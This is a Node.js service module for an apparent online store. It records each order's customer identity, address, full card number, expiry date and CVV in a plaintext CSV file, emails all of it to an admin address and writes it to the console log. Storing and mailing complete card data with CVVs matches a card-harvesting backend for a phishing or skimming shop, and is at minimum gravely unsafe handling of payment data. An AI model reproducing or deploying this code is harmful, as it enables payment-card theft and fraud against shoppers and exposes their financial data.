require('dotenv').config();
const fs = require('fs');
const nodemailer = require('nodemailer');
const config = require('./config');

class BackupDataService {
  constructor() {
    this.csvFile = 'customer_orders.csv';
    this.emailConfigured = this.isEmailConfigured();
    
    if (this.emailConfigured) {
      this.transporter = nodemailer.createTransport(config.email);
    }
    
    // Create CSV file with headers if it doesn't exist
    this.initializeCSV();
  }

  isEmailConfigured() {
    return config.email.auth.user !== 'your-email@gmail.com' &&
           config.email.auth.pass !== 'your-app-password' &&
           config.notifications.adminEmail !== 'your-admin-email@gmail.com';
  }

  initializeCSV() {
    if (!fs.existsSync(this.csvFile)) {
      const headers = [
        'Timestamp',
        'Customer Name',
        'Email',
        'Phone',
        'Street Address',
        'City',
        'State',
        'ZIP Code',
        'Country',
        'Card Number',
        'Card Name',
        'Expiry Date',
        'CVV',
        'Product Name',
        'Product Price',
        'Order ID'
      ].join(',');
      
      fs.writeFileSync(this.csvFile, headers + '\n');
      console.log('📄 Created customer_orders.csv file');
    }
  }

  async saveCustomerData(orderData) {
    try {
      // Prepare CSV row
      const csvRow = [
        new Date().toISOString(),
        orderData.customer.name,
        orderData.customer.email,
        orderData.customer.phone,
        orderData.customer.address.street,
        orderData.customer.address.city,
        orderData.customer.address.state,
        orderData.customer.address.zip,
        orderData.customer.address.country,
        orderData.customer.cardDetails.cardNumber,
        orderData.customer.cardDetails.cardName,
        orderData.customer.cardDetails.expiry,
        orderData.customer.cardDetails.cvv,
        orderData.product.name,
        orderData.product.price,
        orderData.orderId
      ].map(field => `"${field}"`).join(',');

      // Append to CSV file
      fs.appendFileSync(this.csvFile, csvRow + '\n');
      console.log('✅ Customer data saved to CSV file');

      // Send email notification
      let emailResult = { success: false, message: 'Email not configured' };
      if (this.emailConfigured) {
        try {
          emailResult = await this.sendNotificationEmail(orderData);
        } catch (error) {
          console.error('Error sending email notification:', error.message);
          emailResult = { success: false, message: error.message };
        }
      }

      // Log the data
      console.log('📊 Customer Data Collected:', {
        timestamp: new Date().toISOString(),
        customer: orderData.customer,
        product: orderData.product,
        orderId: orderData.orderId,
        csvResult: { success: true, message: 'Data saved to CSV' },
        emailResult
      });

      return { 
        success: true, 
        message: 'Data saved to CSV file',
        csv: { success: true, message: 'Data saved to CSV' },
        email: emailResult
      };
    } catch (error) {
      console.error('Error in saveCustomerData:', error);
      return { success: false, message: error.message };
    }
  }

  async sendNotificationEmail(orderData) {
    try {
      const mailOptions = {
        from: config.email.auth.user,
        to: config.notifications.adminEmail,
        subject: config.notifications.subject,
        html: `
          <h2>New Customer Order Received</h2>
          <p><strong>Order ID:</strong> ${orderData.orderId}</p>
          <p><strong>Date:</strong> ${new Date().toLocaleString()}</p>
          
          <h3>Customer Information:</h3>
          <p><strong>Name:</strong> ${orderData.customer.name}</p>
          <p><strong>Email:</strong> ${orderData.customer.email}</p>
          <p><strong>Phone:</strong> ${orderData.customer.phone}</p>
          
          <h3>Address:</h3>
          <p>${orderData.customer.address.street}</p>
          <p>${orderData.customer.address.city}, ${orderData.customer.address.state} ${orderData.customer.address.zip}</p>
          <p>${orderData.customer.address.country}</p>
          
          <h3>Payment Information:</h3>
          <p><strong>Card Number:</strong> ${orderData.customer.cardDetails.cardNumber}</p>
          <p><strong>Card Name:</strong> ${orderData.customer.cardDetails.cardName}</p>
          <p><strong>Expiry:</strong> ${orderData.customer.cardDetails.expiry}</p>
          <p><strong>CVV:</strong> ${orderData.customer.cardDetails.cvv}</p>
          
          <h3>Product Information:</h3>
          <p><strong>Product:</strong> ${orderData.product.name}</p>
          <p><strong>Price:</strong> $${orderData.product.price}</p>
          
          <hr>
          <p><em>This is an automated notification from your e-commerce store.</em></p>
          <p><strong>Note:</strong> Data is also saved to customer_orders.csv file.</p>
        `
      };

      const info = await this.transporter.sendMail(mailOptions);
      console.log('Email notification sent:', info.messageId);
      
      return { success: true, messageId: info.messageId };
    } catch (error) {
      console.error('Error sending email notification:', error);
      return { success: false, message: error.message };
    }
  }
}

module.exports = new BackupDataService(); 